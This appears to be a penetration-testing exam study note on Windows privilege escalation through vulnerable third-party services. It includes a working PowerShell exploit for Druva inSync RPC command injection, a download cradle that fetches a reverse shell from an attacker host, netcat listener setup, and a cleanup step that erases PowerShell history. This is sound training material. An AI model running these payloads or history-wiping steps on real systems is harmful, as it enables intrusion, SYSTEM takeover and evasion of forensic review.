# ⚙️ 04_Services
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Standard OS privilege escalation vectors are patched, but third-party software is installed.
>
> **FLOW:** ENUMERATE SOFTWARE → MAP TO SERVICES/PORTS → RESEARCH CVEs → EXECUTE PoC
>
> **PRIMARY CHECKS:** `wmic product`, `Get-ItemProperty`, `netstat -ano`, `Get-Process`
>
> **GOAL:** Exploit known vulnerabilities (e.g., command injection, buffer overflows) in third-party services running as `NT AUTHORITY\SYSTEM`.

---

## 🎯 OBJECTIVE

Identify and exploit vulnerable third-party applications running as Windows services. These applications often lack the rigorous security testing of native OS components and frequently run with excessive privileges, providing a direct path to SYSTEM.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Enumerate installed programs (WMI)
wmic product get name, version

# Enumerate installed programs (Registry - faster/more comprehensive)
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select DisplayName, DisplayVersion, Publisher
Get-ItemProperty HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* | Select DisplayName, DisplayVersion

# List all running services
Get-Service | Where-Object {$_.Status -eq "Running"}
```

## Manual

### Service & Port Mapping

```cmd
# Find listening ports and associated PIDs
netstat -ano | findstr LISTENING

# Map PID to process name
tasklist /fi "PID eq <PID>"
# OR in PowerShell:
Get-Process -Id <PID>
```

> [!CHECK]  
> **Look for:**
> - Backup software (Druva inSync, Veeam).
> - Remote management tools (TeamViewer, AnyDesk, VNC).
> - Monitoring agents (SolarWinds, PRTG).
> - Non-standard ports listening on `127.0.0.1` (indicates local RPC/API services).

---

# 🧭 02 — DECISION TREE

```text
                     THIRD-PARTY SOFTWARE FOUND
                          │
                          ▼
                 Is it running as a Service?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Check Service   Check User Context
              Account (SYSTEM?)│
                    │         YES
                    ▼           │
              Research CVEs     ▼
              (Name + Version)  Exploit Client App
                    │           │
                   YES          FAIL
                    │           │
                    ▼           ▼
              Download PoC    Move to next target
              Adapt Payload
                    │
                    ▼
              Execute & Verify SYSTEM
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — RPC Command Injection (e.g., Druva inSync)

> [!WHEN]  
> A vulnerable service (like Druva inSync 6.6.3) listens on a local port (e.g., 6064) and accepts unauthenticated or poorly validated RPC commands.

### CHECK
```powershell
# Verify service and port
netstat -ano | findstr 6064
Get-Process -Id <PID_from_netstat>
# Confirm it's the vulnerable application running as SYSTEM
```

### EXPLOIT
```powershell
# 1. Host payload on attack machine
# shell.ps1: Invoke-PowerShellTcp -Reverse -IPAddress 172.16.5.200 -Port 4444
python3 -m http.server 8080

# 2. Start listener
nc -lvnp 4444

# 3. Execute PoC on target (adapted for Druva inSync 6.6.3)
$cmd = "powershell IEX(New-Object Net.Webclient).downloadString('http://172.16.5.200:8080/shell.ps1')"

$s = New-Object System.Net.Sockets.Socket([System.Net.Sockets.AddressFamily]::InterNetwork, [System.Net.Sockets.SocketType]::Stream, [System.Net.Sockets.ProtocolType]::Tcp)
$s.Connect("127.0.0.1", 6064)

$header = [System.Text.Encoding]::UTF8.GetBytes("inSync PHC RPCW[v0002]")
$rpcType = [System.Text.Encoding]::UTF8.GetBytes("$([char]0x0005)`0`0`0")
$command = [System.Text.Encoding]::Unicode.GetBytes("C:\Windows\System32\cmd.exe /c $cmd")
$length = [System.BitConverter]::GetBytes($command.Length)

$s.Send($header)
$s.Send($rpcType)
$s.Send($length)
$s.Send($command)
```

### VERIFY
Check the Netcat listener for a reverse shell, then run `whoami`.

---

## Attack Vector 2 — General Third-Party Service Exploitation

> [!WHEN]  
> You identify a different vulnerable service (e.g., older Veeam, vulnerable Git client service).

### CHECK
```cmd
# Get exact version
wmic product where "name like '%Veeam%'" get version
```

### EXPLOIT
1. Search Exploit-DB or GitHub: `searchsploit <Application Name> <Version>`
2. Download the PoC to the target machine.
3. Compile if necessary (e.g., C# exploits).
4. Execute the exploit.

> [!WARNING]  
> Always read the PoC code before executing. Ensure it doesn't contain malicious backdoors and understand what arguments it requires.

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Confirm SYSTEM privileges
whoami
whoami /priv

# Access high-value targets
type C:\Users\Administrator\Desktop\flag.txt
```

> [!SUCCESS]  
> Output confirms `nt authority\system`. You have successfully escalated via a third-party vector.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove all dropped exploits, scripts, and reverse shell binaries.

### Action
```cmd
# Delete downloaded PoC scripts
del C:\Tools\Druva.ps1
del C:\Windows\Temp\shell.ps1

# Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
VULNERABLE SERVICES
│
├── Enumerate Software (wmic / Registry)
├── Map to Running Services (netstat / tasklist)
├── Identify Version & Context (SYSTEM?)
├── Search for CVE / PoC
├── Adapt Payload (Reverse Shell)
└── Execute & Verify SYSTEM
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|List Software|`wmic product get name, version`|
|Registry Uninstall|`Get-ItemProperty HKLM:\...\Uninstall\* \| Select DisplayName`|
|Find Listening Ports|`netstat -ano \| findstr LISTENING`|
|Map PID to Process|`tasklist /fi "PID eq <PID>"`|
|Search Exploits|`searchsploit <App> <Version>`|
|Druva Payload|$cmd = "powershell IEX(...) "|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Vulnerable Software|Outdated version scans|Automated patch management|
|Local RPC Exploits|Unexpected localhost connections|Application whitelisting; Network segmentation|
|PowerShell Downloads|Event ID 4104 (Script Block Logging)|Constrained Language Mode; Block outbound HTTP|
|Service Execution|Event ID 4688 (Process creation)|Monitor child processes of known services|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The OS might be patched, but the ecosystem is not.** Third-party software is the most common source of local privilege escalation in modern, well-maintained environments. Always map running processes to their installed versions.

> [!TLDR]  
> **1. Enumerate Software → 2. Check Service Context → 3. Find CVE → 4. Execute PoC → 5. Verify SYSTEM.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

